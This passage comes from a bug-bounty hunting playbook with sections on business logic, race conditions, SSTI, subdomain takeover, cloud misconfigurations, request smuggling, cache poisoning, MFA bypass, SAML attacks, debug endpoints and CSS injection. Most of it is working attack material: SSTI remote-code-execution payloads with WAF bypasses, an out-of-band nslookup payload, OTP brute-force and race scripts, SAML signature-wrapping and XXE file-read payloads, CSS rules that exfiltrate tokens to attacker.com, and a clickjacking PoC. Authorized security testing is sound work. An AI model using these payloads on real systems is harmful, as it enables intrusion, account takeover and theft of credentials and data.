## 5. BUSINESS LOGIC
> Transferred from web3's "incomplete code path" pattern.

### Pattern 1: Fast Path Skips State Update
```python
def redeem_coupon(coupon_code, user_id):
    coupon = get_coupon(coupon_code)
    if coupon.balance >= amount:
        transfer(user_id, amount)
        return  # MISSING: never marks coupon as used!
    coupon.mark_used()
    transfer(user_id, amount)
```

### Pattern 2: Workflow Step Skip
```
Normal: select plan → add payment → confirm → activate
Attack: skip to /confirm?plan=premium&skip_payment=true
```

### Pattern 3: Negative / Zero Bypass
```
POST /api/transfer {"amount": -100}  → credits attacker, debits victim
POST /api/cart {"quantity": 0}       → adds item free
POST /api/refund {"amount": 99999}   → refunds more than purchased
```

### Pattern 4: Race Condition (TOCTOU)
```
Thread 1: checks balance (10 credits) → PASS
Thread 2: checks balance (10 credits) → PASS
Thread 1: deducts → 0 remaining
Thread 2: deducts → -10 remaining (DOUBLE SPEND)
```

---
## 6. RACE CONDITIONS

### Classic Double-Spend
```python
# VULNERABLE
def spend_credit(user_id, amount):
    balance = get_balance(user_id)    # CHECK
    if balance >= amount:
        deduct(user_id, amount)       # USE — gap here

# SECURE (atomic)
rows = db.execute("UPDATE balances SET amount=amount-? WHERE user_id=? AND amount>=?",
                  amount, user_id, amount)
if rows == 0: raise InsufficientBalance()
```

### Testing
```bash
# Turbo Intruder (Burp) with Last-Byte Sync
# Python parallel
import threading, requests
threads = [threading.Thread(target=lambda: requests.post(url, json={'code':'PROMO123'},
           headers={'Authorization': f'Bearer {token}'})) for _ in range(20)]
for t in threads: t.start()
for t in threads: t.join()
```

### Race Targets
- Coupon/promo code redemption
- Gift card / credit spending
- Limited stock purchase
- Rate limit bypass (send before counter increments)
- Email verification token

---
## 14. SSTI — SERVER-SIDE TEMPLATE INJECTION
> Easy to detect, high payout ($2K–$8K). Direct path to RCE.
> **Skill lengkap:** `hunt-ssti` (recon sink → fingerprint → blind → RCE →
> WAF bypass). Bagian ini ringkasan operasional.

### High-value sinks (jangan cuma search bar)
- Email/notification builder: invite subject, signature, campaign body.
- PDF/invoice/report exporter: billing address, company name, receipt note.
- Legacy SSR/CMS page builder: custom theme, bio page, 404/error route.
- Webhook/workflow formatter: Slack/Jira payload template, CSV header.
- AI prompt/agent wrapper: custom system instruction (Jinja2/Liquid).
- Recon signal: UI hints “Use `{{first_name}}` to personalize”.

### Detection Payloads (try all)
```
${{<%[%'"}}%\   ← polyglot
{{7*7}}          → 49 = Jinja2 / Twig (ambiguous)
{{7*'7'}}        → 7777777 = Jinja2 (not Twig)
{{7*'7'}}        → 49 = Twig (PHP coercion)
${7*7}           → 49 = Freemarker / Velocity / Thymeleaf / Smarty / Mako
<%= 7*7 %>       → 49 = ERB (Ruby) / EJS (Node)
#{7*7}           → 49 = Mako / Ruby Slim / Pug
*{7*7}           → 49 = Spring Thymeleaf
```
**False positive:** `{{7*7}}` in Angular/Vue SPA = CSTI, not SSTI.

### Blind SSTI (async worker / email / PDF)
- Escape: `}}}{{7*7}}{{`
- Time: `{{range(10000000)|list}}` (Jinja2), `#set($x=1..9999999)` (Velocity)
- OOB: `{{''.__class__.__mro__[1].__subclasses__()[X]('nslookup UNIQUE.oast.pro',shell=True)}}`
- Error: `{{1/0}}` → 500 `ZeroDivisionError`
- Check your own inbox on password-reset & team-invite templates (202 =
  bukan bukti).

### RCE Payloads

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
```

### Sandbox / WAF bypass (Jinja2)
Blocked `__init__`, `os`, `popen`:
```jinja
{{cycler|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')['os']['popen']('id')|attr('read')()}}
```
Or move blocked strings to a query param: `?c=__init__` +
`{{cycler|attr(request.args.c)}}` → 200 OK `uid=33(www-data)`.
Other tricks: `|attr`, hex/unicode escapes, string concat, `lipsum.__globals__`,
`cycler`, `joiner`, `namespace`, `request`.

### Where to Test
```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

---
## 15. SUBDOMAIN TAKEOVER
> Quick wins. $200–$3K. Systematic and automatable.

### Detection
```bash
# Dangling CNAMEs
cat /tmp/subs.txt | dnsx -silent -cname -resp | grep "CNAME" | tee /tmp/cnames.txt

# Automated detection
nuclei -l /tmp/subs.txt -t ~/nuclei-templates/takeovers/ -o /tmp/takeovers.txt
```

### Quick-Kill Fingerprints
```
"There isn't a GitHub Pages site here"  → GitHub Pages — register the repo
"NoSuchBucket"                          → AWS S3 — create the bucket
"No such app"                           → Heroku — create the app
"404 Web Site not found"                → Azure App Service
"Fastly error: unknown domain"          → Fastly CDN
"project not found"                     → GitLab Pages
```

### Impact Escalation
```
Basic takeover                    → Low/Medium
+ Cookies (domain=.target.com)    → High (credential theft)
+ OAuth redirect_uri registered   → Critical (ATO)
+ CSP allowlist entry             → Critical (XSS anywhere)
```

---
## 16. CLOUD / INFRA MISCONFIGS

### S3 / GCS / Azure Blob
```bash
# S3 listing
curl -s "https://TARGET-NAME.s3.amazonaws.com/?max-keys=10"
aws s3 ls s3://target-bucket-name --no-sign-request

# Try common bucket names
for name in target target-backup target-assets target-prod target-staging; do
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done

# Firebase open rules
curl -s "https://TARGET-APP.firebaseio.com/.json"   # read
curl -s -X PUT "https://TARGET-APP.firebaseio.com/test.json" -d '"pwned"'  # write
```

### EC2 Metadata (via SSRF)
```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/  # role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME  # keys
```

### Exposed Admin Panels
```
/jenkins  /grafana  /kibana  /elasticsearch  /swagger-ui.html
/phpMyAdmin  /.env  /config.json  /api-docs  /server-status
```

---
## 17. HTTP REQUEST SMUGGLING
> Lowest dup rate. $5K–$30K. PortSwigger research by James Kettle.

### CL.TE (Content-Length front, Transfer-Encoding back)
```http
POST / HTTP/1.1
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### Detection
```
1. Burp extension: HTTP Request Smuggler
2. Right-click request → Extensions → HTTP Request Smuggler → Smuggle probe
3. Manual timing: CL.TE probe + ~10s delay = backend waiting for rest of body
```

### Header case sensitivity (h3/Nuxt, CVE-2026-23527)

`Transfer-Encoding` wajib dibandingkan case-insensitive. Framework yang
memakai `.includes("chunked")` case-sensitive akan melewatkan `ChunKed`:

```http
POST /api/action HTTP/1.1
Host: target
Transfer-Encoding: ChunKed

5
Hello
0

```

- Proxy mengenali chunked dan meneruskan body; h3 menganggap body kosong,
  merespons tanpa menghabiskan body → sisa byte menjadi request berikutnya.
- Varian: `Chunked`, `CHUNKED`, `ChunKed`, `chunKed`, `chunked `.
- Oracle: kirim tanpa terminating `0\r\n\r\n`; server yang benar menunggu
  (hang), yang bug langsung 200.
- Bounded satu request; jangan smuggling ke data user lain.

### Impact Chain
```
Poison next request → access admin as victim
Steal credentials → capture victim's session
Cache poisoning → stored XSS at scale
```

---
## 18. CACHE POISONING / WEB CACHE DECEPTION

> Host-header/cache poisoning: load `hunt-host-header`.

### Cache Poisoning
```bash
# Unkeyed header injection
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
# If "evil.com" reflected in response body AND gets cached → all users get poisoned page

# Param Miner (Burp extension) — finds unkeyed headers automatically
Right-click → Extensions → Param Miner → Guess headers
```

### Web Cache Deception
```bash
# Trick cache into storing victim's private response
# Victim visits: https://target.com/account/settings/nonexistent.css
# Cache sees .css → caches the private response
# Attacker requests same URL → gets victim's data

# Variants:
/account/settings%2F..%2Fstatic.css
/account/settings;.css
/account/settings/.css
```

### Detection
```bash
curl -s -I https://target.com/account | grep -i "cache-control\|x-cache\|age"
# If: no Cache-Control: private + x-cache: HIT → cacheable private data
```

---
## 19. MFA / 2FA BYPASS
> Growing bug class — 9 patterns (P8 OTP array, P9 empty-storage race: playbook `classes/mfa-bypass.md`). Pays High/Critical when it enables ATO without prior session.

### Pattern 1: No Rate Limit on OTP
```bash
# Test with ffuf — all 1M 6-digit codes
ffuf -u "https://target.com/api/verify-otp" \
  -X POST -H "Content-Type: application/json" \
  -H "Cookie: session=YOUR_SESSION" \
  -d '{"otp":"FUZZ"}' \
  -w <(seq -w 000000 999999) \
  -fc 400,429 -t 5
# -t 5 (slow down) — aggressive rates get 429 or ban
```

**Lockout normalization bypass (2026):** rate limiter menghitung string email
mentah, sedangkan account lookup menormalkan. Varian
`victim+1@example.com`, `victim(1)@example.com`, `VICTIM@example.com`,
`v.i.c.t.i.m@example.com`, `victim(x9)@example.com` bisa memberi kuota baru
untuk akun yang sama. Bounded; buktikan counter terpisah, jangan brute-force
massal. Detail: `hunt-parser-bypass` §4.

### Pattern 2: OTP Not Invalidated After Use
```
1. Login → receive OTP "123456" → enter it → success
2. Logout → login again with same credentials
3. Try OTP "123456" again
4. If accepted → OTP never invalidated = ATO (attacker sniffs OTP once, reuses forever)
```

### Pattern 3: Response Manipulation
```
1. Enter wrong OTP → capture response in Burp
2. Change {"success":false} → {"success":true} (or 401 → 200)
3. Forward → if app proceeds → client-side only MFA check
```

### Pattern 4: Skip MFA Step (Workflow Bypass)
```bash
# After entering password, app sets a "pre-mfa" cookie → redirects to /mfa
# Test: skip /mfa entirely, access /dashboard directly with pre-mfa cookie
# If app grants access without MFA = auth flow bypass = Critical
curl -s -b "session=PRE_MFA_SESSION" https://target.com/dashboard
```

### Pattern 5: Race on MFA Verification
```python
import asyncio, aiohttp

async def verify(session, otp):
    async with session.post("https://target.com/api/mfa/verify",
                            json={"otp": otp}) as r:
        return r.status, await r.text()

async def race():
    cookies = {"session": "YOUR_SESSION"}
    async with aiohttp.ClientSession(cookies=cookies) as s:
        # Send same OTP simultaneously from two browsers
        results = await asyncio.gather(verify(s, "123456"), verify(s, "123456"))
        print(results)
asyncio.run(race())
```

### Pattern 6: Backup Code Brute Force
```
Backup codes: typically 8 alphanumeric = 36^8 = ~2.8T (too large)
BUT: check if backup codes are only 6-8 digits = 1-10M range = feasible with no rate limit
Also test: can backup codes be reused after exhaustion? Some apps regenerate predictably.
```

### Pattern 7: "Remember This Device" Trust Escalation
```
1. Complete MFA once on Device A (attacker's browser)
2. Capture the "remember device" cookie
3. Present that cookie from a new IP/browser
4. If MFA skipped = device trust not bound to IP/UA = ATO from any location
```

### Pattern 8: OTP as Array (`includes()`)
```
{"otp": ["0000","0001",...,"9999"]} in ONE request; also null/true/{} type swaps.
```

### Pattern 9: Empty-Storage Race → `null`
```
OTP store created empty, code written later → fire generate + {"data": null} in parallel.
Own account; vary timing/value before calling it dead. Detail: classes/mfa-bypass.md.
```

### MFA Chain Escalation
```
Rate limit bypass + no lockout = ATO (Critical)
Response manipulation = client-side only check = Critical
Skip MFA step = auth flow bypass = Critical
OTP reuse = persistent session hijack = High
```

---
## 20. SAML / SSO ATTACKS
> SSO bugs frequently pay High–Critical. XML parsers are notoriously inconsistent.

### Attack Surface
```bash
# Find SAML endpoints
cat recon/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp"
# Key endpoints: /saml/acs (assertion consumer service), /sso/saml, /auth/saml/callback
```

### Attack 1: XML Signature Wrapping (XSW)
```xml
<!-- BEFORE: valid assertion by user@company.com -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>

<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>  <!-- Attacker-controlled -->
  </saml:Assertion>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```

### Attack 2: Comment Injection in NameID
```xml
<!-- XML strips comments before passing to app -->
<NameID>admin<!---->@company.com</NameID>
<!-- Signature computed over: "admin@company.com" (with comment) -->
<!-- App receives: "admin@company.com" (comment stripped) -->
<!-- Works when signer and processor handle comments differently -->
```

### Attack 3: Signature Stripping
```
1. Decode SAMLResponse: echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. Re-encode: cat saml.xml | gzip | base64 -w0 (or just base64 -w0)
5. Submit — if server doesn't verify signature presence = admin ATO
```

### Attack 4: XXE in SAML Assertion
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion>
  <NameID>&xxe;</NameID>
</saml:Assertion>
```

### Attack 5: NameID Manipulation
```
Test these NameID values:
- admin@company.com (generic admin)
- administrator@company.com
- support@target.com
- Any email found in disclosed reports for this program
- ${7*7} (SSTI if NameID gets rendered in a template)
```

### Tools
```bash
# SAMLRaider (Burp extension) — automated XSW testing
# BApp Store → SAMLRaider → intercept SAMLResponse → SAML Raider tab

# Manual workflow:
echo "BASE64_SAML" | base64 -d > saml.xml
# Edit saml.xml
base64 -w0 saml.xml  # Re-encode
# URL-encode the result before sending as SAMLResponse parameter
```

### SAML Triage
```
XSW successful   = Critical (ATO any user)
Sig stripping    = Critical (ATO any user)
Comment injection = High (ATO admin)
XXE in assertion = High (file read / SSRF)
NameID manip     = Medium/High (depends on what NameID maps to)
```

---
## 21. ERROR DISCLOSURE / DEBUG ENDPOINTS
> Stack traces and framework debug surfaces — chain into secret extraction → ATO. Single bug-bounty/SKILL.md already lists `/actuator/env`, `/.env`, `/server-status`, Laravel `/horizon` / `/telescope`, WordPress `/wp-json/wp/v2/users`, etc. This section covers the **detection signatures** and **triggering techniques** that turn those paths into payable chains.

> Workflow fail-open/verbose error: load `hunt-exceptional-conditions`.

### Framework Stack Trace Regex
Grep response bodies (4xx and 5xx) for these — each implies a known exploitation playbook.

```
Django           Traceback \(most recent call last\)              → check DEBUG=True page → DB creds, SECRET_KEY → forge sessions
Spring/Java      at \S+\(.*\.java:\d+\)|NestedServletException   → look for /actuator/* → /env → secrets / JWT key
Symfony (PHP)    Whoops\\Run|\\\\Symfony\\\\.*\\\\Exception        → check /_profiler/ → request tokens → replay/auth bypass
Rails            /app/controllers/|/gems/.*\.rb:\d+:in            → check dev mode → web-console RCE
ASP.NET (YSOD)   \[\w+Exception:|Server Error in '.+' Application  → check trace.axd, elmah.axd → request replay
PHP              (Warning|Fatal error|Notice):.*on line \d+        → path disclosure → LFI / config leak
Node.js          Error: .*\n\s+at \S+ \(.*:\d+:\d+\)               → look for /__debug__/, source maps
Go               goroutine \d+ \[running\]:|runtime/panic\.go      → expvar at /debug/vars, /debug/pprof
```

### Framework Debug Surfaces — Not Yet Listed Elsewhere
> `/.env` / `/.env.local` / `/.env.production` / `/actuator/*` / `/server-status` / `/server-info` / `elmah.axd` / `trace.axd` / `/.git/config` / Laravel `/horizon` / `/telescope` / WordPress `/wp-json/wp/v2/users` — **already covered** in bug-bounty/SKILL.md and wordlists/sensitive-files.txt. Don't re-probe.

```
Symfony          /_profiler/             → list every request + tokens → replay user requests
Symfony          /_profiler/phpinfo      → environment dump
Django           /__debug__/             → django-debug-toolbar panels (SQL, settings)
Django           /admin/                 → defaults to /admin/ if not renamed
Next.js          /_next/data/            → SSR payload leak (server-rendered JSON exposed)
Next.js          /_next/static/chunks/   → JS chunks with hardcoded secrets
Go expvar        /debug/vars             → leaks memstats, cmdline, env vars
Go pprof         /debug/pprof/           → goroutine stacks (memory layout, secrets in flight)
Spring Boot      /actuator/heapdump      → full JVM heap → grep secrets out
Spring Boot      /actuator/mappings      → endpoint list including hidden internal routes
Spring Boot      /actuator/loggers       → modify log level to leak more data
GraphQL          ?debug=1 / ?debug=true  → some servers expand errors with debug flag
Java             /META-INF/MANIFEST.MF   → dependency versions → CVE chain
```

### Triggering Stack Traces (when no debug endpoint exposed)
Inject malformed input on existing parameters — many apps still leak traces on unexpected types.

```
Numeric ID → string         /api/user/abc                       → ORM error with column names
Numeric ID → negative       /api/user/-1                        → unhandled signed overflow
Numeric ID → boundary       /api/user/9999999999999999999       → int overflow / type cast error
JSON null where object      {"user": null}                      → NullPointerException
JSON array where object     {"user": []}                        → ClassCastException
Truncated/malformed JSON    {"user":                            → parser stack trace
%00 in path                 /api/user/1%00.json                 → path normalisation difference
Oversized page param        ?page=99999999                      → OOM or query timeout trace
Wrong content-type          POST JSON as Content-Type: text/xml → XML parser dump
Empty multipart boundary    Content-Type: multipart/form-data;  → Busboy / Undici stack trace
Unicode normalisation       /api/user/admin​               → diff path between sanitiser and DB
```

### Chains That Pay
```
Stack trace -> framework version -> public CVE -> RCE             High–Critical
/actuator/env -> spring.datasource.password -> DB access           Critical
/actuator/env -> JWT signing key -> forge admin token              Critical (ATO)
/actuator/heapdump -> grep secrets -> AWS access keys              Critical
/_profiler/ -> capture victim session token -> account takeover    Critical
/_next/data/ -> SSR-rendered API responses -> IDOR without auth    High
DEBUG=True (Django) -> SECRET_KEY leak -> session forgery          Critical
PHP path disclosure -> LFI parameter discovered earlier -> RCE     Critical
Stack trace alone (no chain)                                       Low → likely N/A
```

### Triage
```
Secrets visible (DB creds, JWT key, API keys)        = Critical (chain to ATO/data)
Framework version + public CVE matching              = High–Critical (verify with PoC)
PII / internal IP / hostname in stack trace          = Medium (information disclosure)
Path disclosure only (no secrets)                    = Low/Info (chain to LFI to upgrade)
"Yellow page" / "Internal Server Error" generic      = N/A — no signal
```

---
## 22. CSS INJECTION
> CSS can exfil data and hijack clicks **without executing JavaScript**. Because CSP targets script execution — not stylesheet rules — CSS injection often survives on sites with strict CSP, making it a high-value residual attack surface. Two primitives combined: (1) attribute selectors match DOM by content, (2) properties like `background: url()` and `@import` fire HTTP requests when matched.

### Where this appears
| Context | Example targets |
|---|---|
| User-customizable CSS / themes | Tumblr, Medium custom CSS, Slack themes, Notion embeds, phpBB themes |
| HTML email rendering | Gmail, Outlook, Mailchimp (real CVEs across all three) |
| Forum / CMS rich text | WordPress posts, Confluence custom CSS, MediaWiki user CSS |
| HTML-to-PDF pipelines | Headless Chrome rendering invoices/reports (CSS runs server-side) |
| Server-side template injection side-effect | SSTI rendered into `<style>` block; user-controlled `style` attributes |
| Markdown engines | Some allow `<style>` or `style=` attributes by default |

### Attribute Selector Exfiltration — Core Attack
Steal a CSRF token / API key / password reset token one character at a time. **Works with no JavaScript, survives strict CSP.**

```css
/* Round 1 — leak first character of token */
input[name="csrf"][value^="a"] { background: url(//attacker.com/?c=a) }
input[name="csrf"][value^="b"] { background: url(//attacker.com/?c=b) }
input[name="csrf"][value^="c"] { background: url(//attacker.com/?c=c) }
/* ... 62 rules covering [a-zA-Z0-9] ... */
```

**Mechanics:**
1. Victim loads page containing `<input value="abc123def456">`
2. Browser evaluates all 62 rules — **only one matches** (`value^="a"`)
3. That match triggers `background: url(...)` → browser fires `GET //attacker.com/?c=a`
4. Attacker's server log: "first character = `a`"
5. Round 2: attacker rewrites CSS with `value^="aa"`, `value^="ab"`, ..., `value^="az"` — leaks second character
6. Token of length N is fully extracted in N rounds (or via more advanced single-pass `:has()` + sibling-selector tricks on modern Chrome)

**Single-character variants:**
- `[value^="X"]` — prefix
- `[value$="X"]` — suffix (useful for keystroke logging on `<input>`s)
- `[value*="X"]` — substring (less precise but works for short alphabets)

### Opacity Clickjacking — Concrete PoC for the "chain" requirement
Plugin's conditionally-valid table requires "clickjacking + sensitive action + working PoC" — here's the working PoC template:

```html
<!-- Hosted on attacker.com -->
<button style="position:absolute;top:50px;left:50px;z-index:1;">Click to win iPhone!</button>
<iframe src="https://target.com/account/delete?confirm=1"
        style="position:absolute;top:50px;left:50px;
               width:200px;height:50px;
               opacity:0;z-index:9999;"></iframe>
```

The transparent iframe sits *over* the visible button. Victim sees "win iPhone" and clicks — actually clicks the delete-account confirm button on target.com under their logged-in session. Adjust `top/left/width/height` to overlay the exact sensitive control (transfer button, change-email submit, OAuth consent "Approve").

**Verification checklist for the PoC:**
- [ ] X-Frame-Options not set OR set to `ALLOWALL`
- [ ] CSP `frame-ancestors` not set OR includes wildcard / attacker domain
- [ ] Target action requires only a click (no second confirmation)
- [ ] Logged-in cookies are `SameSite=None` or omitted → cross-site iframe still authenticated

### `@import` — Attacker-Controlled Stylesheet
If a sanitizer strips `<script>` but allows `@import` or `url()` in user CSS, the attacker pulls in an arbitrary remote stylesheet:

```css
@import url(https://attacker.com/evil.css);
```

Now attacker controls **all** styling on the page: overlay phishing forms, hide warning banners, reposition cancel/confirm buttons, etc.

### Font-Based Character Oracle (rare but real)
Use `unicode-range` in `@font-face` to detect whether a specific Unicode character is present, triggering a download only if so. Each fired font request = "this character is present." Useful for leaking short data (PINs, OTP digits visible in the DOM).

```css
@font-face { font-family: x; src: url(//attacker.com/?d=5);
             unicode-range: U+0035; }  /* fires only if "5" rendered on page */
```

### Chains That Pay
```
Attribute selector + CSRF token form  -> token exfil -> CSRF on sensitive action  High
Attribute selector + input[type=password] (rendered)  -> credential exfil partial  High
Opacity clickjacking + transfer/delete/email-change   -> account compromise        Medium/High
@import + phishing form overlay                       -> credential theft          High
Font side-channel + short rendered data (PIN/OTP)     -> character oracle          Low–Medium (chain)
CSS injection with no exfil/overlay path              -> N/A standalone
```

### Triage
```
Attribute selector exfils real sensitive data (token/password/SSN)     = High
@import or full stylesheet control + working phishing PoC              = High
Opacity overlay + completes a sensitive action in PoC                  = Medium/High
Only cosmetic CSS allowed (no url()/@import) + no exfil path           = N/A
url() blocked but transforms/positioning allowed                       = Info (clickjacking-only chain)
HTML email CSS rendering with rendered attacker styles                 = Medium (case-by-case)
```
